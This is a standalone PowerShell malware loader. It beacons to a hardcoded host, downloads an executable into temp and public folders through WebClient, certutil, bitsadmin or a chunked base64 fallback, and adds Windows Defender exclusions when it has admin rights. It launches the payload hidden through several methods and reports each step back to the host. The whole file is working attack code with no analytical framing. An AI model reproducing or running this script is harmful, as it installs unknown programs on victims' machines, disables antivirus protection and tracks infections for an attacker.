$t='newtoken'
$h='192.0.2.18'
$s='http://'+$h
$pv=$PSVersionTable.PSVersion.Major
if(-not $pv){ $pv=2 }
$b='x86'
if($env:PROCESSOR_ARCHITECTURE -eq 'AMD64'){ $b='x64' }
if($env:PROCESSOR_ARCHITEW6432){ $b='x64' }
$w=New-Object Net.WebClient
$w.Headers.Add('User-Agent','Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
$sum=0
foreach($ch in $t.ToCharArray()){ $sum=$sum+[int]$ch }
$vi=$sum % 8
$v=$s+'/v/v'+$vi+'.exe'
$u2=$s+'/nw2.exe'
$r2='https://download.example.org/client.exe'
$list=@($r2,$v,$u2)
$payloadPath=$env:TEMP+'\nwt'+$t+'.exe'
$d2='C:\Windows\Temp\nwt'+$t+'.exe'
$d3=$env:PUBLIC+'\nwt'+$t+'.exe'
$d4='C:\ProgramData\nwt'+$t+'.exe'
try{ $w.DownloadString($s+'/hit?t='+$t+'&c=b0&v='+$pv+'&b='+$b+'&i='+$vi) }catch{}
$good=0
foreach($u in $list){
  if($good -eq 1){ break }
  Remove-Item $payloadPath -Force -ErrorAction SilentlyContinue
  try{ $w.DownloadFile($u,$payloadPath) }catch{}
  if((Test-Path $payloadPath) -and ((Get-Item $payloadPath).Length -gt 1410000)){ $good=1 }
}
if($good -eq 0){
  Remove-Item $d2 -Force -ErrorAction SilentlyContinue
  certutil -urlcache -split -f $u2 $d2 | Out-Null
  if((Test-Path $d2) -and ((Get-Item $d2).Length -gt 1410000)){ $payloadPath=$d2; $good=1 }
}
if($good -eq 0){
  Remove-Item $d3 -Force -ErrorAction SilentlyContinue
  bitsadmin /transfer nemjob /download /priority high $u2 $d3 | Out-Null
  if((Test-Path $d3) -and ((Get-Item $d3).Length -gt 1410000)){ $payloadPath=$d3; $good=1 }
}
if($good -eq 0){
  $bb=$env:TEMP+'\nw'+$t+'.b64'
  Remove-Item $bb -Force -ErrorAction SilentlyContinue
  for($i=0;$i -lt 29;$i++){
    $c=''
    try{ $c=[string]$w.DownloadString($s+'/p2/'+$i) }catch{}
    if($c.Length -gt 1000){ Add-Content -Path $bb -Value $c -ErrorAction SilentlyContinue }
  }
  $raw=''
  if(Test-Path $bb){ $raw=[string]((Get-Content -Raw $bb) -replace '\s','') }
  if($raw.Length -gt 100000){
    try{ $by=[Convert]::FromBase64String($raw); [IO.File]::WriteAllBytes($payloadPath,$by) }catch{}
    if((Test-Path $payloadPath) -and ((Get-Item $payloadPath).Length -gt 1410000)){ $good=1 }
  }
}
if($good -eq 0){ try{ $w.DownloadString($s+'/hit?t='+$t+'&c=d9&v='+$pv+'&b='+$b) }catch{}; return }
$sz=[string]((Get-Item $payloadPath).Length)
try{ $w.DownloadString($s+'/hit?t='+$t+'&c=d1&d='+$sz+'&v='+$pv+'&b='+$b) }catch{}
if($env:USERNAME -eq 'SYSTEM' -or (New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)){
  try{ Add-MpPreference -ExclusionPath $payloadPath -ErrorAction SilentlyContinue }catch{}
  try{ Add-MpPreference -ExclusionProcess $payloadPath -ErrorAction SilentlyContinue }catch{}
}
$pr=$null
$er=''
try{ $pr=Start-Process -FilePath $payloadPath -WindowStyle Hidden -PassThru -ErrorAction Stop }catch{ $er=[string]$_.Exception.Message; $er=$er -replace ' ','_'; if($er.Length -gt 140){ $er=$er.Substring(0,140) } }
Start-Sleep -Seconds 6
$a=0
$ex='-'
if($pr){ if($pr.HasExited){ $ex=[string]$pr.ExitCode; if($ex -eq '0'){ $a=1 } } else { $ex='run'; $a=1 } }
if($a -eq 0){ $q=Get-Process -Name ('nwt'+$t) -ErrorAction SilentlyContinue; if($q){ $a=1; $ex='proc' } }
try{ $w.DownloadString($s+'/hit?t='+$t+'&c=e1&d='+$a+'&e='+$ex+'&g='+$er+'&v='+$pv+'&b='+$b) }catch{}
if($a -eq 0){
  Copy-Item $payloadPath $d4 -Force -ErrorAction SilentlyContinue
  $pr2=$null
  try{ $pr2=Start-Process -FilePath $d4 -WindowStyle Hidden -PassThru -ErrorAction Stop }catch{}
  Start-Sleep -Seconds 6
  if($pr2){ if($pr2.HasExited){ if([string]$pr2.ExitCode -eq '0'){ $a=1 } } else { $a=1 } }
  if($a -eq 0){ $q=Get-Process -Name ('nwt'+$t) -ErrorAction SilentlyContinue; if($q){ $a=1 } }
  try{ $w.DownloadString($s+'/hit?t='+$t+'&c=e2&d='+$a) }catch{}
}
if($a -eq 0){
  try{ $r=([wmiclass]"Win32_Process").Create($payloadPath) }catch{ $r=$null }
  Start-Sleep -Seconds 6
  if($r -and [string]$r.ReturnValue -eq '0'){ $a=1 }
  if($a -eq 0){ $q=Get-Process -Name ('nwt'+$t) -ErrorAction SilentlyContinue; if($q){ $a=1 } }
  $rv='-'
  if($r){ $rv=[string]$r.ReturnValue }
  try{ $w.DownloadString($s+'/hit?t='+$t+'&c=w1&d='+$a+'&e='+$rv) }catch{}
}
if($a -eq 0){
  cmd /c ('start "" /b "'+$payloadPath+'"') | Out-Null
  Start-Sleep -Seconds 6
  $q=Get-Process -Name ('nwt'+$t) -ErrorAction SilentlyContinue
  if($q){ $a=1 }
  try{ $w.DownloadString($s+'/hit?t='+$t+'&c=s4&d='+$a) }catch{}
}
Start-Sleep -Seconds 8
$q=Get-Process -Name ('nwt'+$t) -ErrorAction SilentlyContinue
$z=0
if($q){ $z=1 }
try{ $w.DownloadString($s+'/hit?t='+$t+'&c=f1a&d='+$z+'&v='+$pv+'&b='+$b) }catch{}
